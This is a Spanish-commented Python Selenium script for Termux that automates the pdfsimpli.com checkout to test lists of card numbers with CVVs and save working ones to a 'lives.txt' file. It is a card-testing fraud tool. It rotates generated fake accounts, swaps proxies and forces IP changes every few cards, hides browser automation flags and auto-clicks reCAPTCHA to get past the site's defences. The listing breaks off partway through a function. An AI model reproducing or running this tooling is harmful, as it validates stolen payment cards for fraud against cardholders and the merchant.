# bot_pdf_simplificado_ultra_rapido_termux_downloads.py
import sys
import os
import time
import random
import traceback
import json
import requests
from selenium import webdriver
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.common.keys import Keys
from selenium.webdriver.support.ui import Select
from selenium.common.exceptions import TimeoutException, NoSuchElementException, ElementClickInterceptedException

class BotPDFSimpli:
    def __init__(self):
        self.driver = None
        self.wait = None
        
        # RUTAS ADAPTADAS PARA TERMUX - TODOS LOS ARCHIVOS EN DOWNLOADS
        termux_home = "/data/data/com.termux/files/home"
        self.ruta_descargas = os.path.join(termux_home, "storage", "downloads")
        
        # Todos los archivos en la carpeta downloads
        self.ruta_pdf = self.ruta_descargas
        self.archivo_tarjetas = os.path.join(self.ruta_descargas, "tarjetas.txt")
        self.archivo_cuentas = os.path.join(self.ruta_descargas, "cuentas_pdfsimpli.json")
        self.archivo_proxies = os.path.join(self.ruta_descargas, "proxies.txt")
        self.archivo_lives = os.path.join(self.ruta_descargas, "lives.txt")
        
        # Ruta específica de Chromium en Termux
        self.chromium_path = "/data/data/com.termux/files/usr/bin/chromium"
        
        # Control de cuentas y límites
        self.cuentas = []
        self.cuenta_actual_index = 0
        self.tarjetas_procesadas_en_cuenta_actual = 0
        self.max_tarjetas_por_cuenta = 3
        
        # Sistema de proxies
        self.proxies = []
        self.proxy_actual = None
        self.ip_actual = None
        self.cargar_proxies()
        
        # Cargar o generar cuentas
        self.cargar_o_generar_cuentas()
        
        # Configuración específica para Termux
        self.termux_mode = True
        
        print(f"📁 Rutas configuradas:")
        print(f"   - Tarjetas: {self.archivo_tarjetas}")
        print(f"   - Proxies: {self.archivo_proxies}")
        print(f"   - Lives: {self.archivo_lives}")
        print(f"   - PDF: {self.ruta_pdf}")
        
    def configurar_navegador_con_proxy(self, proxy=None):
        """Configurar navegador Chrome con proxy - VERSIÓN TERMUX"""
        try:
            options = Options()
            
            # CONFIGURACIÓN PARA TERMUX
            options.binary_location = self.chromium_path  # Ruta específica de Chromium
            options.add_argument("--ignore-certificate-errors")
            options.add_argument("--ignore-ssl-errors")
            options.add_argument("--disable-web-security")
            options.add_argument("--disable-blink-features=AutomationControlled")
            options.add_experimental_option("excludeSwitches", ["enable-automation", "enable-logging"])
            options.add_experimental_option('useAutomationExtension', False)
            options.add_argument("--no-sandbox")
            options.add_argument("--disable-dev-shm-usage")
            options.add_argument("--window-size=1024,768")
            options.add_argument("--disable-gpu")  # Importante para Termux
            
            # User agent para móvil
            options.add_argument("--user-agent=Mozilla/5.0 (Linux; Android 10; Mobile) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.120 Mobile Safari/537.36")
            
            if proxy:
                options.add_argument(f'--proxy-server={proxy}')
            
            # Preferencias optimizadas para Termux
            prefs = {
                "profile.default_content_setting_values.notifications": 2,
                "profile.managed_default_content_settings.images": 1,
                "download.default_directory": self.ruta_descargas,
                "download.prompt_for_download": False,
                "download.directory_upgrade": True,
                "safebrowsing.enabled": False,
            }
            options.add_experimental_option("prefs", prefs)
            
            # En Termux, ChromeDriver debe estar en el PATH
            self.driver = webdriver.Chrome(options=options)
            self.driver.execute_cdp_cmd('Security.setIgnoreCertificateErrors', {'ignore': True})
            self.driver.execute_script("Object.defineProperty(navigator, 'webdriver', {get: () => undefined})")
            
            self.driver.set_page_load_timeout(30)
            self.wait = WebDriverWait(self.driver, 15)
            
            return True
            
        except Exception as e:
            print(f"❌ Error configurando navegador con proxy: {e}")
            return False

    def configurar_navegador_sin_proxy(self):
        """Configurar navegador sin proxy - VERSIÓN TERMUX"""
        try:
            options = Options()
            
            # CONFIGURACIÓN PARA TERMUX
            options.binary_location = self.chromium_path  # Ruta específica de Chromium
            options.add_argument("--ignore-certificate-errors")
            options.add_argument("--ignore-ssl-errors")
            options.add_argument("--disable-web-security")
            options.add_argument("--disable-blink-features=AutomationControlled")
            options.add_experimental_option("excludeSwitches", ["enable-automation", "enable-logging"])
            options.add_experimental_option('useAutomationExtension', False)
            options.add_argument("--no-sandbox")
            options.add_argument("--disable-dev-shm-usage")
            options.add_argument("--window-size=1024,768")
            options.add_argument("--disable-gpu")  # Importante para Termux
            options.add_argument("--user-agent=Mozilla/5.0 (Linux; Android 10; Mobile) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.120 Mobile Safari/537.36")
            
            prefs = {
                "profile.default_content_setting_values.notifications": 2,
                "profile.managed_default_content_settings.images": 1,
                "download.default_directory": self.ruta_descargas,
                "download.prompt_for_download": False,
                "download.directory_upgrade": True,
                "safebrowsing.enabled": False,
            }
            options.add_experimental_option("prefs", prefs)
            
            # En Termux, ChromeDriver debe estar en el PATH
            self.driver = webdriver.Chrome(options=options)
            self.driver.execute_cdp_cmd('Security.setIgnoreCertificateErrors', {'ignore': True})
            self.driver.execute_script("Object.defineProperty(navigator, 'webdriver', {get: () => undefined})")
            
            self.driver.set_page_load_timeout(30)
            self.wait = WebDriverWait(self.driver, 15)
            
            return True
            
        except Exception as e:
            print(f"❌ Error configurando navegador sin proxy: {e}")
            return False

    def obtener_ip_actual(self):
        """Obtener la IP actual del navegador - VERSIÓN ULTRA RÁPIDA"""
        try:
            # Intentar solo el servicio más rápido
            servicios_ip = ["https://api.ipify.org?format=text"]
            
            for servicio in servicios_ip:
                try:
                    self.driver.get(servicio)
                    time.sleep(1)
                    
                    if "ipify" in servicio:
                        ip_element = self.driver.find_element(By.TAG_NAME, "body")
                        ip = ip_element.text.strip()
                        if ip and len(ip) > 7 and '.' in ip:
                            self.ip_actual = ip
                            return ip
                except:
                    continue
            
            return None
            
        except Exception as e:
            return None

    def cambio_ip_manual_obligatorio(self, ip_anterior):
        """Cambio manual obligatorio de IP - VERSIÓN RÁPIDA"""
        print("\n🔒 CAMBIO MANUAL DE IP OBLIGATORIO")
        
        intentos = 0
        while intentos < 60:
            nueva_ip = self.obtener_ip_actual()
            
            if nueva_ip and nueva_ip != ip_anterior:
                print(f"🎉 IP CAMBIADA: {ip_anterior} -> {nueva_ip}")
                return True
            else:
                time.sleep(3)
                intentos += 1
        
        return False

    def forzar_cambio_ip_cada_6_tarjetas(self, ip_anterior, cuenta_actual, cuentas_usadas_en_esta_ip):
        """Forzar cambio de IP cada 6 tarjetas - VERSIÓN RÁPIDA"""
        print("\n🔄 FORZANDO CAMBIO DE IP CADA 6 TARJETAS")
        
        # 1. PRIMERO INTENTAR CON PROXIES DE LA LISTA
        if self.proxies:
            proxy = self.obtener_proxy_aleatorio()
            
            if proxy and self.configurar_navegador_con_proxy(proxy):
                self.proxy_actual = proxy
                
                if self.verificar_cambio_ip(ip_anterior, max_intentos=3):
                    nueva_cuenta = self.obtener_proxima_cuenta()
                    if nueva_cuenta:
                        return nueva_cuenta, 1, self.ip_actual
        
        # 2. MODO MANUAL OBLIGATORIO
        if self.cambio_ip_manual_obligatorio(ip_anterior):
            if self.configurar_navegador_sin_proxy():
                nueva_cuenta = self.obtener_proxima_cuenta()
                if nueva_cuenta:
                    return nueva_cuenta, 1, self.ip_actual
        
        return None, cuentas_usadas_en_esta_ip, ip_anterior

    def verificar_cambio_ip(self, ip_anterior, max_intentos=5):
        """Verificar que la IP ha cambiado - VERSIÓN RÁPIDA"""
        intentos = 0
        while intentos < max_intentos:
            try:
                ip_actual = self.obtener_ip_actual()
                
                if not ip_actual:
                    intentos += 1
                    time.sleep(2)
                    continue
                
                if ip_actual != ip_anterior:
                    return True
                else:
                    # Cambiar proxy rápidamente
                    if self.proxies:
                        proxy = self.obtener_proxy_aleatorio()
                        
                        if self.driver:
                            self.driver.quit()
                        
                        if self.configurar_navegador_con_proxy(proxy):
                            self.proxy_actual = proxy
                        else:
                            if not self.configurar_navegador_sin_proxy():
                                return False
                    
                    intentos += 1
                    time.sleep(3)
                    
            except Exception:
                intentos += 1
                time.sleep(2)
        
        return False

    def cambiar_cuenta_con_verificacion_ip(self):
        """Cambiar de cuenta con verificación obligatoria de IP - VERSIÓN RÁPIDA"""
        # 1. Obtener IP actual rápidamente
        ip_anterior = None
        for intento in range(2):
            ip_anterior = self.obtener_ip_actual()
            if ip_anterior:
                break
            time.sleep(1)
        
        if not ip_anterior:
            return self.obtener_proxima_cuenta()
        
        # 2. Cerrar navegador actual
        if self.driver:
            self.driver.quit()
        
        # 3. Obtener nueva cuenta
        nueva_cuenta = self.obtener_proxima_cuenta()
        if not nueva_cuenta:
            return None
        
        # 4. Configurar nuevo navegador con proxy diferente
        proxy = self.obtener_proxy_aleatorio()
        if proxy and self.configurar_navegador_con_proxy(proxy):
            self.proxy_actual = proxy
        else:
            if not self.configurar_navegador_sin_proxy():
                return None
        
        # 5. Verificación rápida de cambio de IP
        if not self.verificar_cambio_ip(ip_anterior, max_intentos=3):
            return None
        
        return nueva_cuenta

    def cambiar_cuenta_sin_cambiar_ip(self):
        """Cambiar de cuenta manteniendo la misma IP - VERSIÓN RÁPIDA"""
        proxy_actual = self.proxy_actual
        
        if self.driver:
            self.driver.quit()
        
        nueva_cuenta = self.obtener_proxima_cuenta()
        if not nueva_cuenta:
            return None
        
        if proxy_actual and self.configurar_navegador_con_proxy(proxy_actual):
            pass
        else:
            if not self.configurar_navegador_sin_proxy():
                return None
        
        return nueva_cuenta
        
    def generar_nombre_aleatorio(self):
        """Generar nombre aleatorio para la tarjeta"""
        nombres = ["Juan", "Maria", "Carlos", "Ana", "Luis", "Laura"]
        apellidos = ["Garcia", "Rodriguez", "Gonzalez", "Fernandez", "Lopez"]
        
        nombre = random.choice(nombres)
        apellido = random.choice(apellidos)
        return f"{nombre} {apellido}"
        
    def guardar_tarjeta_valida(self, tarjeta):
        """Guardar tarjeta válida en archivo lives.txt"""
        try:
            with open(self.archivo_lives, "a", encoding="utf-8") as f:
                linea = f"{tarjeta['numero']}|{tarjeta['mes']}|{tarjeta['anio']}|{tarjeta['cvv']}\n"
                f.write(linea)
            print(f"\033[92m💾 TARJETA VÁLIDA GUARDADA: {tarjeta['numero']}\033[0m")
            return True
        except Exception as e:
            print(f"❌ Error guardando tarjeta válida: {e}")
            return False

    def eliminar_tarjeta_del_archivo(self, tarjeta):
        """Eliminar tarjeta procesada del archivo tarjetas.txt"""
        try:
            if not os.path.exists(self.archivo_tarjetas):
                return False
                
            with open(self.archivo_tarjetas, 'r', encoding='utf-8') as f:
                lineas = f.readlines()
            
            nueva_lineas = []
            tarjeta_encontrada = False
            tarjeta_str = f"{tarjeta['numero']}|{tarjeta['mes']}|{tarjeta['anio']}|{tarjeta['cvv']}"
            
            for linea in lineas:
                linea_limpia = linea.strip()
                if linea_limpia and not linea_limpia.startswith('#'):
                    if linea_limpia == tarjeta_str and not tarjeta_encontrada:
                        tarjeta_encontrada = True
                        continue
                nueva_lineas.append(linea)
            
            if tarjeta_encontrada:
                with open(self.archivo_tarjetas, 'w', encoding='utf-8') as f:
                    f.writelines(nueva_lineas)
                print(f"🗑️  Tarjeta eliminada del archivo: {tarjeta['numero'][:8]}...")
                return True
            return False
            
        except Exception as e:
            print(f"❌ Error eliminando tarjeta del archivo: {e}")
            return False

    def verificar_resultado_tarjeta(self, numero_tarjeta, tarjeta_actual=None):
        """Verificar resultado por URL de confirmación - VERSIÓN CON 10 SEGUNDOS"""
        try:
            print("⏳ Esperando 10 segundos para detectar confirmación...")
            time.sleep(10)
            
            # PRIMERO: Verificar URL de confirmación (método más confiable)
            current_url = self.driver.current_url
            print(f"🔗 URL actual: {current_url}")
            
            if "pdfsimpli.com/app/billing/confirmation" in current_url:
                print("✅ ✅ ✅ PAGO EXITOSO DETECTADO POR URL - Tarjeta VÁLIDA")
                if tarjeta_actual:
                    self.guardar_tarjeta_valida(tarjeta_actual)
                return True
            
            # SEGUNDO: Búsqueda exhaustiva de indicadores de éxito
            indicadores_exito = [
                (By.XPATH, "//*[contains(text(), 'Payment successful')]"),
                (By.XPATH, "//*[contains(text(), 'payment successful')]"),
                (By.XPATH, "//*[contains(text(), 'Payment Successful')]"),
                (By.XPATH, "//*[contains(text(), 'Pago exitoso')]"),
                (By.XPATH, "//*[contains(text(), 'pago exitoso')]"),
                (By.XPATH, "//*[contains(text(), 'Thank you')]"),
                (By.XPATH, "//*[contains(text(), 'thank you')]"),
            ]
            
            for selector in indicadores_exito:
                try:
                    elemento_exito = WebDriverWait(self.driver, 3).until(
                        EC.presence_of_element_located(selector)
                    )
                    if elemento_exito and elemento_exito.is_displayed():
                        print("✅ ✅ ✅ PAGO EXITOSO DETECTADO - Tarjeta VÁLIDA")
                        if tarjeta_actual:
                            self.guardar_tarjeta_valida(tarjeta_actual)
                        return True
                except:
                    continue
            
            # TERCERO: Verificación exhaustiva en page_source
            try:
                page_source = self.driver.page_source.lower()
                if any(term in page_source for term in ['payment successful', 'pago exitoso', 'thank you', 'transaction completed']):
                    print("✅ ✅ ✅ PAGO EXITOSO EN PÁGINA - Tarjeta VÁLIDA")
                    if tarjeta_actual:
                        self.guardar_tarjeta_valida(tarjeta_actual)
                    return True
            except:
                pass
            
            # CUARTO: Botón Close como fallback - CORREGIDO: Ahora se cierra DESPUÉS de la verificación
            selectores_boton_close = [
                (By.XPATH, "//button[contains(@class, 'bg-ps-reskin-radial') and contains(text(), 'Close')]"),
                (By.XPATH, "//button[contains(@class, 'bg-ps-reskin-radial')]"),
                (By.XPATH, "//button[contains(text(), 'Close')]"),
            ]
            
            close_encontrado = False
            for selector in selectores_boton_close:
                try:
                    boton_close = WebDriverWait(self.driver, 3).until(
                        EC.visibility_of_element_located(selector)
                    )
                    if boton_close and boton_close.is_displayed():
                        print("❌ Botón Close VISIBLE detectado - Tarjeta NO válida")
                        self.driver.execute_script("arguments[0].click();", boton_close)
                        time.sleep(2)
                        close_encontrado = True
                        break
                except:
                    continue
            
            if close_encontrado:
                return False
            
            # QUINTO: Si no se detecta nada claro, verificar por elementos de error
            indicadores_error = [
                (By.XPATH, "//*[contains(text(), 'declined')]"),
                (By.XPATH, "//*[contains(text(), 'error')]"),
                (By.XPATH, "//*[contains(text(), 'invalid')]"),
            ]
            
            for selector in indicadores_error:
                try:
                    elemento_error = WebDriverWait(self.driver, 2).until(
                        EC.presence_of_element_located(selector)
                    )
                    if elemento_error and elemento_error.is_displayed():
                        print("❌ Error detectado en página - Tarjeta NO válida")
                        return False
                except:
                    continue
            
            print("❌ No se detectó confirmación de pago después de 10 segundos - Tarjeta NO válida")
            return False
                
        except Exception as e:
            print(f"❌ Error verificando resultado: {e}")
            return False

    def limpiar_pagina_despues_de_error(self):
        """Limpiar la página después de un error - VERSIÓN RÁPIDA"""
        try:
            current_url = self.driver.current_url
            if "pdfsimpli.com/app/billing/confirmation" in current_url:
                return True
            
            # Cerrar botón Close si aparece después del error
            self.cerrar_boton_close_despues_de_error()
            time.sleep(1)
            
            if self.verificar_pagina_pago():
                return True
            else:
                self.driver.refresh()
                time.sleep(3)
                
                if self.verificar_pagina_pago():
                    return True
                else:
                    return False
                    
        except Exception:
            return False

    def cerrar_boton_close_despues_de_error(self):
        """Cerrar botón Close DESPUÉS de error de tarjeta - FUNCIÓN CORREGIDA"""
        try:
            print("🔍 Buscando botón Close después de error de tarjeta...")
            
            selectores_boton_close = [
                (By.XPATH, "//button[contains(@class, 'bg-ps-reskin-radial') and contains(text(), 'Close')]"),
                (By.XPATH, "//button[contains(@class, 'bg-ps-reskin-radial')]"),
                (By.XPATH, "//button[contains(text(), 'Close')]"),
            ]
            
            for selector in selectores_boton_close:
                try:
                    boton_close = WebDriverWait(self.driver, 3).until(
                        EC.element_to_be_clickable(selector)
                    )
                    if boton_close and boton_close.is_displayed():
                        print("🔴 Botón Close detectado - CERRANDO después de error")
                        self.driver.execute_script("arguments[0].click();", boton_close)
                        time.sleep(2)
                        print("✅ Botón Close cerrado correctamente")
                        return True
                except:
                    continue
            
            print("✅ No se encontró botón Close después del error")
            return False
            
        except Exception as e:
            print(f"⚠️ Error buscando botón Close después de error: {e}")
            return False

    def cargar_proxies(self):
        """Cargar lista de proxies desde archivo"""
        try:
            if os.path.exists(self.archivo_proxies):
                with open(self.archivo_proxies, 'r', encoding='utf-8') as f:
                    lineas = f.readlines()
                    for linea in lineas:
                        linea = linea.strip()
                        if linea and not linea.startswith('#'):
                            self.proxies.append(linea)
                print(f"📥 Proxies cargados: {len(self.proxies)}")
            else:
                print("ℹ️ No se encontró archivo de proxies")
        except Exception as e:
            print(f"⚠️ Error cargando proxies: {e}")
            pass
    
    def crear_archivo_proxies_ejemplo(self):
        """Crear archivo de ejemplo para proxies"""
        try:
            with open(self.archivo_proxies, 'w', encoding='utf-8') as f:
                f.write("# Formato: ip:puerto o usuario:contraseña@ip:puerto\n")
        except Exception:
            pass
    
    def obtener_proxy_aleatorio(self):
        """Obtener un proxy aleatorio de la lista"""
        if not self.proxies:
            return None
        return random.choice(self.proxies)
    
    def cargar_o_generar_cuentas(self):
        """Cargar cuentas desde archivo o generarlas si no existen"""
        try:
            if os.path.exists(self.archivo_cuentas):
                with open(self.archivo_cuentas, 'r', encoding='utf-8') as f:
                    data = json.load(f)
                    self.cuentas = data.get('cuentas', [])
                print(f"📥 Cuentas cargadas: {len(self.cuentas)}")
            else:
                print("ℹ️ Generando nuevas cuentas...")
                self.generar_lista_cuentas()
                self.guardar_cuentas()
        except Exception as e:
            print(f"⚠️ Error cargando cuentas: {e}")
            self.generar_lista_cuentas()
            self.guardar_cuentas()
    
    def guardar_cuentas(self):
        """Guardar cuentas en archivo JSON"""
        try:
            data = {
                'cuentas': self.cuentas,
                'ultima_actualizacion': time.strftime("%Y-%m-%d %H:%M:%S"),
                'total_cuentas': len(self.cuentas)
            }
            with open(self.archivo_cuentas, 'w', encoding='utf-8') as f:
                json.dump(data, f, indent=2, ensure_ascii=False)
            print(f"💾 Cuentas guardadas: {len(self.cuentas)}")
        except Exception as e:
            print(f"❌ Error guardando cuentas: {e}")
            pass
    
    def generar_lista_cuentas(self):
        """Generar lista de cuentas para rotación"""
        nombres = ['juan', 'maria', 'carlos', 'ana', 'luis']
        apellidos = ['garcia', 'rodriguez', 'gonzalez', 'fernandez', 'lopez']
        
        self.cuentas = []
        
        for i in range(1, 51):
            nombre = random.choice(nombres)
            apellido = random.choice(apellidos)
            numero = random.randint(10000, 99999)
            dominio = random.choice(['gmail.com', 'outlook.com'])
            
            email = f"{nombre}.{apellido}{numero}@{dominio}"
            password = f"{nombre.capitalize()}{apellido.capitalize()}{random.randint(100, 999)}!"
            
            self.cuentas.append({
                "email": email,
                "password": password,
                "usada": False,
                "tarjetas_procesadas": 0,
                "fecha_creacion": time.strftime("%Y-%m-%d %H:%M:%S"),
                "ultimo_uso": None,
                "exitosas": 0,
                "fallidas": 0
            })
    
    def obtener_proxima_cuenta(self):
        """Obtener la siguiente cuenta disponible"""
        cuentas_disponibles = [c for c in self.cuentas if not c.get('usada', False) or c.get('tarjetas_procesadas', 0) < self.max_tarjetas_por_cuenta]
        
        if not cuentas_disponibles:
            return None
        
        cuentas_no_usadas = [c for c in cuentas_disponibles if not c.get('usada', False)]
        if cuentas_no_usadas:
            cuenta = random.choice(cuentas_no_usadas)
        else:
            cuenta = random.choice(cuentas_disponibles)
        
        self.cuenta_actual_index = self.cuentas.index(cuenta)
        return cuenta
    
    def marcar_cuenta_usada(self, exito=True):
        """Marcar cuenta como usada y actualizar estadísticas"""
        if self.cuenta_actual_index < len(self.cuentas):
            cuenta = self.cuentas[self.cuenta_actual_index]
            cuenta['usada'] = True
            cuenta['ultimo_uso'] = time.strftime("%Y-%m-%d %H:%M:%S")
            
            if exito:
                cuenta['tarjetas_procesadas'] = cuenta.get('tarjetas_procesadas', 0) + 1
                cuenta['exitosas'] = cuenta.get('exitosas', 0) + 1
            else:
                cuenta['tarjetas_procesadas'] = cuenta.get('tarjetas_procesadas', 0) + 1
                cuenta['fallidas'] = cuenta.get('fallidas', 0) + 1
            
            self.guardar_cuentas()

    def verificar_error_registro(self):
        """Verificar si aparece el mensaje de error de registro"""
        try:
            selectores_error = [
                (By.XPATH, "//p[contains(@class, 'text-red-500') and contains(text(), 'Max registration attempt exhausted')]"),
            ]
            
            for selector in selectores_error:
                try:
                    elemento = WebDriverWait(self.driver, 1).until(
                        EC.presence_of_element_located(selector)
                    )
                    if elemento and elemento.is_displayed():
                        return True
                except:
                    continue
            return False
            
        except Exception:
            return False

    def resolver_recaptcha_automático(self):
        """Resolver automáticamente el reCAPTCHA haciendo clic en el checkbox"""
        try:
            print("🔄 Intentando resolver reCAPTCHA automáticamente...")
            
            # Buscar el iframe del reCAPTCHA
            iframes = self.driver.find_elements(By.TAG_NAME, "iframe")
            recaptcha_iframe = None
            
            for iframe in iframes:
                try:
                    src = iframe.get_attribute("src")
                    if src and "google.com/recaptcha" in src:
                        recaptcha_iframe = iframe
                        break
                except:
                    continue
            
            if recaptcha_iframe:
                # Cambiar al iframe del reCAPTCHA
                self.driver.switch_to.frame(recaptcha_iframe)
                
                # Buscar y hacer clic en el checkbox usando el ID proporcionado
                try:
                    checkbox = WebDriverWait(self.driver, 5).until(
                        EC.element_to_be_clickable((By.ID, "recaptcha-anchor"))
                    )
                    
                    # Hacer clic en el checkbox
                    self.driver.execute_script("arguments[0].click();", checkbox)
                    print("✅ Clic automático en reCAPTCHA realizado")
                    
                    # Volver al contenido principal
                    self.driver.switch_to.default_content()
                    
                    # Esperar a que se procese el reCAPTCHA
                    time.sleep(3)
                    
                    # Verificar si apareció el desafío de imágenes
                    if self.verificar_desafio_imagenes():
                        print("⚠️ Apareció desafío de imágenes - requiriendo intervención manual")
                        return False
                    else:
                        print("✅ reCAPTCHA resuelto automáticamente")
                        return True
                        
                except Exception as e:
                    print(f"❌ Error haciendo clic en reCAPTCHA: {e}")
                    self.driver.switch_to.default_content()
                    return False
            else:
                print("❌ No se encontró el iframe del reCAPTCHA")
                return False
                
        except Exception as e:
            print(f"❌ Error en resolución automática de reCAPTCHA: {e}")
            self.driver.switch_to.default_content()
            return False

    def verificar_desafio_imagenes(self):
        """Verificar si apareció el desafío de imágenes después del clic"""
        try:
            # Buscar el iframe del desafío
            iframes = self.driver.find_elements(By.TAG_NAME, "iframe")
            
            for iframe in iframes:
                try:
                    src = iframe.get_attribute("src")
                    if src and "google.com/recaptcha/api2/bframe" in src:
                        return True
                except:
                    continue
            
            return False
        except:
            return False

    def esperar_y_resolver_captcha_mejorado(self):
        """Versión mejorada que primero intenta automático y luego manual"""
        try:
            print("🔍 Detectando reCAPTCHA...")
            
            # Primero intentar resolución automática
            if self.detectar_recaptcha():
                print("🎯 reCAPTCHA detectado, intentando resolución automática...")
                
                # Intentar resolver automáticamente
                if self.resolver_recaptcha_automático():
                    return True
                
                # Si la automática falla, esperar resolución manual
                print("⏳ Esperando resolución MANUAL del reCAPTCHA...")
                start_time = time.time()
                
                while time.time() - start_time < 60:  # 60 segundos máximo
                    if not self.detectar_recaptcha():
                        print("✅ reCAPTCHA resuelto manualmente")
                        return True
                    
                    if self.verificar_error_registro():
                        return False
                    
                    time.sleep(2)
                
                print("❌ Tiempo agotado para reCAPTCHA manual")
                return False
            else:
                print("✅ No se detectó reCAPTCHA, continuando...")
                return True
                
        except Exception as e:
            print(f"⚠️ Error en resolución de reCAPTCHA: {e}")
            return True

    def detectar_recaptcha(self, timeout=1):
        """Detectar si hay un reCAPTCHA v2 en la página"""
        try:
            selectores_recaptcha = [
                "iframe[src*='google.com/recaptcha']",
                ".g-recaptcha",
            ]
            
            for selector in selectores_recaptcha:
                try:
                    elemento = WebDriverWait(self.driver, 0.5).until(
                        EC.presence_of_element_located((By.CSS_SELECTOR, selector))
                    )
                    if elemento and elemento.is_displayed():
                        return True
                except:
                    continue
            return False
        except Exception:
            return False

    def delay_aleatorio(self, min_seg=0.5, max_seg=1.5):
        """Espera aleatoria optimizada"""
        delay = random.uniform(min_seg, max_seg)
        time.sleep(delay)
        return delay

    def esperar_elemento(self, by, value, timeout=10):
        """Esperar elemento con mejor manejo de errores"""
        try:
            elemento = WebDriverWait(self.driver, timeout).until(
                EC.presence_of_element_located((by, value))
            )
            return elemento
        except TimeoutException:
            return None

    def esperar_elemento_clicable(self, by, value, timeout=10):
        """Esperar elemento clicable"""
        try:
            elemento = WebDriverWait(self.driver, timeout).until(
                EC.element_to_be_clickable((by, value))
            )
            return elemento
        except TimeoutException:
            return None

    def hacer_clic_seguro(self, elemento, descripcion="elemento"):
        """Hacer clic con manejo de errores"""
        try:
            self.driver.execute_script("arguments[0].scrollIntoView({block: 'center'});", elemento)
            self.delay_aleatorio(0.3, 0.7)
            elemento.click()
            return True
        except ElementClickInterceptedException:
            try:
                self.driver.execute_script("arguments[0].click();", elemento)
                return True
            except:
                return False
        except Exception:
            return False

    def verificar_archivo_pdf(self):
        """Verificar archivo PDF"""
        try:
            if not os.path.exists(self.ruta_pdf):
                print(f"❌ No existe la ruta: {self.ruta_pdf}")
                return None
                
            archivos = [f for f in os.listdir(self.ruta_pdf) if f.lower().endswith('.pdf')]
            if not archivos:
                print(f"❌ No se encontraron archivos PDF en: {self.ruta_pdf}")
                return None
                
            pdf_path = os.path.join(self.ruta_pdf, archivos[0])
            print(f"📄 PDF encontrado: {pdf_path}")
            return pdf_path
            
        except Exception as e:
            print(f"❌ Error verificando PDF: {e}")
            return None

    def subir_pdf(self, ruta_pdf):
        """Subir PDF - VERSIÓN ULTRA RÁPIDA"""
        try:
            self.delay_aleatorio(2, 3)
            
            # Buscar el botón de upload rápidamente
            selectores_upload = [
                (By.ID, "ctaHeroButton_link"),
                (By.XPATH, "//button[contains(text(), 'Upload')]"),
            ]
            
            boton_upload = None
            for selector in selectores_upload:
                try:
                    boton_upload = WebDriverWait(self.driver, 5).until(
                        EC.element_to_be_clickable(selector)
                    )
                    if boton_upload:
                        break
                except:
                    continue
            
            if not boton_upload:
                return False
                
            if not self.hacer_clic_seguro(boton_upload, "botón de upload"):
                return False
                
            self.delay_aleatorio(1, 2)
            
            # Buscar el input de archivo
            inputs_archivo = self.driver.find_elements(By.CSS_SELECTOR, "input[type='file']")
            if not inputs_archivo:
                return False
            
            inputs_archivo[0].send_keys(ruta_pdf)
            
            # Espera reducida para subida
            self.delay_aleatorio(3, 5)
            
            # Verificación rápida de éxito
            indicadores_exito = [
                (By.ID, "ConvertContinue"),
                (By.XPATH, "//*[contains(text(), 'Convert')]"),
            ]
            
            for indicador in indicadores_exito:
                try:
                    if WebDriverWait(self.driver, 3).until(EC.presence_of_element_located(indicador)):
                        return True
                except:
                    continue
            
            return True
                
        except Exception as e:
            print(f"❌ Error subiendo PDF: {e}")
            return False

    def hacer_clic_convert_continue(self):
        """Hacer clic en ConvertContinue - VERSIÓN ULTRA RÁPIDA"""
        try:
            # Buscar rápidamente
            selectores_convert = [
                (By.ID, "ConvertContinue"),
                (By.XPATH, "//button[contains(text(), 'Convert')]"),
            ]
            
            for selector in selectores_convert:
                try:
                    elemento = WebDriverWait(self.driver, 5).until(
                        EC.element_to_be_clickable(selector)
                    )
                    if elemento and elemento.is_displayed():
                        try:
                            elemento.click()
                        except:
                            self.driver.execute_script("arguments[0].click();", elemento)
                        
                        self.delay_aleatorio(2, 3)
                        return True
                except:
                    continue
            
            return False
                
        except Exception as e:
            print(f"❌ Error en ConvertContinue: {e}")
            return False

    def hacer_clic_descarga(self):
        """Hacer clic en descarga"""
        try:
            elemento = self.esperar_elemento_clicable(By.ID, "congDwnaut", 5)
            if elemento and self.hacer_clic_seguro(elemento, "botón de descarga"):
                self.delay_aleatorio(5, 8)
                return True
            return False
            
        except Exception as e:
            print(f"❌ Error en descarga: {e}")
            return False

    def encontrar_elemento_por_varios_selectores(self, selectores, timeout=5):
        """Encontrar elemento por varios selectores"""
        for selector in selectores:
            try:
                elemento = WebDriverWait(self.driver, timeout).until(
                    EC.element_to_be_clickable(selector)
                )
                return elemento
            except:
                continue
        return None

    def buscar_y_completar_campo_tarjeta_corregido(self, tarjeta_actual):
        """Buscar y completar campo de tarjeta en iframe específico - VERSIÓN RÁPIDA"""
        try:
            iframes = self.driver.find_elements(By.TAG_NAME, "iframe")
            if len(iframes) > 1:
                self.driver.switch_to.frame(iframes[1])
                
                selectores_tarjeta = [
                    (By.ID, "data"),
                    (By.NAME, "cardNumber"),
                ]
                
                for selector in selectores_tarjeta:
                    try:
                        campo = WebDriverWait(self.driver, 1).until(
                            EC.presence_of_element_located(selector)
                        )
                        
                        maxlength = campo.get_attribute('maxlength')
                        if maxlength and int(maxlength) >= 16:
                            numero_tarjeta = tarjeta_actual['numero']
                            campo.click()
                            campo.clear()
                            campo.send_keys(numero_tarjeta)
                            self.driver.switch_to.default_content()
                            return True
                        
                    except:
                        continue
                
                self.driver.switch_to.default_content()
            
            return self.buscar_y_completar_campo_tarjeta_fallback(tarjeta_actual)
            
        except Exception as e:
            print(f"❌ Error completando tarjeta: {e}")
            self.driver.switch_to.default_content()
            return self.buscar_y_completar_campo_tarjeta_fallback(tarjeta_actual)

    def buscar_y_completar_campo_tarjeta_fallback(self, tarjeta_actual):
        """Fallback para buscar campo de tarjeta en todos los iframes - VERSIÓN RÁPIDA"""
        iframes = self.driver.find_elements(By.TAG_NAME, "iframe")
        
        for i, iframe in enumerate(iframes):
            try:
                self.driver.switch_to.frame(iframe)
                
                selectores_tarjeta = [
                    (By.ID, "data"),
                    (By.NAME, "cardNumber"),
                ]
                
                for selector in selectores_tarjeta:
                    try:
                        campo = WebDriverWait(self.driver, 0.5).until(
                            EC.presence_of_element_located(selector)
                        )
                        
                        maxlength = campo.get_attribute('maxlength')
                        if maxlength and int(maxlength) >= 16:
                            numero_tarjeta = tarjeta_actual['numero']
                            campo.click()
                            campo.clear()
                            campo.send_keys(numero_tarjeta)
